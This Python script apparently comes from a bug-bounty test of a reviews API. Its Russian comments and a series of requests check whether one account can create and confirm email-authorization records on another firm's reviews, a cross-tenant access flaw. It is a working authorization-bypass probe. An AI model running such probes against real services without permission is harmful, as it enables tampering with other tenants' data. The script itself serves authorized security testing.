#!/usr/bin/env python3
# step16b_mail_auth_diff.py — Шаг 16.4: дифференциальный контроль записи авторизации отзыва.
#
# ЧТО УЖЕ ИЗВЕСТНО (step16_mail_auth.txt):
#   add-mail-auth  -> 200 ВСЕГДА, в том числе БЕЗ JWT (A3) => авторизация не требуется
#   retry-mail     -> 404 на МОЁМ отзыве 13395737, 200 на отзыве 13403655 (фирма ACC2)
#   confirm-mail   -> 404 на моём, 403 «Был передан неверный токен!» на чужом
#   => 404 = нет записи авторизации для отзыва; 403-token = запись ЕСТЬ, проверяется токен.
#   => на чужом отзыве дошли до валидации токена, ownership НЕ проверялся.
#
# ЧТО ПРОВЕРЯЕМ ЗДЕСЬ (без писем на новые адреса, только свои):
#   D1 retry-mail по 13386108 (отзыв ACC2, записи ещё нет)      -> ожидаем 404 (нет записи)
#   D2 add-mail-auth по 13386108 (ЧУЖОЙ для ACC1 отзыв)         -> 200?
#   D3 retry-mail по 13386108 (после D2)                        -> 200 = запись создана ACC1
#   D4 retry-mail по 97072-отзыву (если есть) / 13388127 (свой) -> контроль на своей фирме
#   D5 add-mail-auth по 13388127 (свой) + retry                 -> работает ли на своей фирме
#   D6 retry-mail по 13403655 с ДРУГИМ email (E2)               -> 200 = параметр email уважается
#
# Смысл: если D2+D3 дают «запись создана на чужом отзыве» — это уже серверный эффект
# кросс-тенантной записи, измеримый БЕЗ чтения почты (404 -> 200 по одному и тому же id).
#
# Usage: python3 _tools/step16b_mail_auth_diff.py

import json
import os
import sys
import time

import requests

API = os.environ.get("API_BASE", "https://myreviews.dev/v1")
BB = os.environ.get("BB_HEADER", "X-Bug-Bounty: Al_x_Pv")
OUT = "_session/_tmp/step16b_diff.txt"
PAUSE = 2.0

F_ACC1 = 96978
F_ACC2 = 97071
R_OWN = 13395737        # свой отзыв ACC1 (rating=0, через create-negative)
R_OWN2 = 13388127       # свой отзыв ACC1 (rating=5, обычный)
R_ACC2 = 13386108       # отзыв ACC2 (для ACC1 — чужая фирма)
R_ACC2_NEW = 13403655   # отзыв ACC2, по которому уже вызывали add-mail-auth

_l = None


def log(*a):
    s = " ".join(str(x) for x in a) if a else ""
    print(s)
    if _l:
        _l.write(s + "\n")
        _l.flush()


def load_env(path=".env"):
    for raw in open(path, encoding="utf-8"):
        s = raw.strip()
        if not s or s.startswith("#") or "=" not in s:
            continue
        k, v = s.split("=", 1)
        k = k.strip()
        if not k.replace("_", "").isalnum():
            continue
        v = v.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
            v = v[1:-1]
        os.environ.setdefault(k, v)


def mask(m):
    if not m or "@" not in m:
        return "***"
    a, b = m.split("@", 1)
    return f"{a[:2]}***@{b}"


S = requests.Session()
S.headers.update({"X-Bug-Bounty": BB, "Accept": "application/json"})


def get(path, token=None):
    h = {"Authorization": f"Bearer {token}"} if token else {}
    r = S.get(f"{API}/{path}", headers=h, timeout=40)
    time.sleep(PAUSE)
    return r


def brief(r, limit=160):
    try:
        j = r.json()
        if isinstance(j, dict):
            return f"{r.status_code} message={str(j.get('message'))[:100]!r}"
    except Exception:
        pass
    return f"{r.status_code} {r.text[:limit]!r}"


def main():
    global _l
    os.makedirs("_session/_tmp", exist_ok=True)
    _l = open(OUT, "w", encoding="utf-8")
    load_env()
    T1 = os.environ["MR_ACC1_JWT"]
    T2 = os.environ["MR_ACC2_JWT"]
    E1 = os.environ["MR_ACC1_EMAIL"]
    E2 = os.environ["MR_ACC2_EMAIL"]

    log("=== STEP16.4: дифференциальный контроль записи авторизации отзыва ===")
    log("время:", time.strftime("%Y-%m-%dT%H:%M:%S%z"))
    log(f"почты: ACC1={mask(E1)} ACC2={mask(E2)}")
    log("")

    res = {}

    log(f"### D1. retry-mail по {R_ACC2} (отзыв ACC2) ДО любого add-mail-auth — контроль «нет записи»")
    r = get(f"review/retry-mail?id={R_ACC2}&email={E1}", T1)
    res[f"D1 retry {R_ACC2} до"] = r.status_code
    log("  ->", brief(r))

    log("")
    log(f"### D2. add-mail-auth ACC1 -> ЧУЖОЙ для ACC1 отзыв {R_ACC2}, почта ACC1")
    r = get(f"review/add-mail-auth?id={R_ACC2}&email={E1}&name=Mr16diff", T1)
    res[f"D2 add-mail-auth {R_ACC2}"] = r.status_code
    log("  ->", brief(r))

    log("")
    log(f"### D3. retry-mail по {R_ACC2} ПОСЛЕ D2 — если 200, запись создана запросом ACC1")
    r = get(f"review/retry-mail?id={R_ACC2}&email={E1}", T1)
    res[f"D3 retry {R_ACC2} после"] = r.status_code
    log("  ->", brief(r))

    log("")
    log(f"### D4. retry-mail по своему отзыву {R_OWN2} ДО add-mail-auth — контроль на своей фирме")
    r = get(f"review/retry-mail?id={R_OWN2}&email={E1}", T1)
    res[f"D4 retry {R_OWN2} до"] = r.status_code
    log("  ->", brief(r))

    log("")
    log(f"### D5a. add-mail-auth по своему отзыву {R_OWN2}, своя почта")
    r = get(f"review/add-mail-auth?id={R_OWN2}&email={E1}&name=Mr16own", T1)
    res[f"D5a add-mail-auth {R_OWN2}"] = r.status_code
    log("  ->", brief(r))

    log("")
    log(f"### D5b. retry-mail по своему отзыву {R_OWN2} ПОСЛЕ add-mail-auth")
    r = get(f"review/retry-mail?id={R_OWN2}&email={E1}", T1)
    res[f"D5b retry {R_OWN2} после"] = r.status_code
    log("  ->", brief(r))

    log("")
    log(f"### D6. retry-mail по {R_ACC2_NEW} с ДРУГОЙ почтой (E2) — уважается ли параметр email")
    r = get(f"review/retry-mail?id={R_ACC2_NEW}&email={E2}", T1)
    res["D6 retry с другим email"] = r.status_code
    log("  ->", brief(r))

    log("")
    log(f"### D7. confirm-mail по {R_ACC2} (запись создана в D2) с неверным кодом 0000")
    r = get(f"review/confirm-mail?id={R_ACC2}&email={E1}&token=0000", T1)
    res[f"D7 confirm {R_ACC2} 0000"] = r.status_code
    log("  ->", brief(r))

    log("")
    log("### D8. Публичный виджет 97071 — изменилось ли что-то на карточке (effect)")
    r = get(f"widget/get-reviews/{F_ACC2}")
    try:
        j = r.json()
        arr = j if isinstance(j, list) else (j.get("data") if isinstance(j, dict) else [])
        log(f"  http={r.status_code} отзывов={len(arr) if isinstance(arr, list) else '?'}")
        for rv in (arr or [])[:5]:
            if isinstance(rv, dict):
                log(f"    id={rv.get('id')} username={rv.get('username')!r} "
                    f"keys={sorted(rv.keys())[:12]}")
    except Exception as e:
        log(f"  {r.status_code} {r.text[:150]} ({e})")

    log("")
    log("### ИТОГ")
    for k, v in res.items():
        log(f"  {k:28s} {v}")
    log("")
    log("### ЧТЕНИЕ РЕЗУЛЬТАТА")
    log("  D1=404 и D3=200  -> запись авторизации на ЧУЖОМ отзыве создана запросом ACC1 (эффект)")
    log("  D4=404 и D5b=200 -> тот же механизм на своей фирме (контроль механизма)")
    log("  D7=403-token     -> ownership не проверяется, проверяется только токен")
    _l.close()


if __name__ == "__main__":
    main()
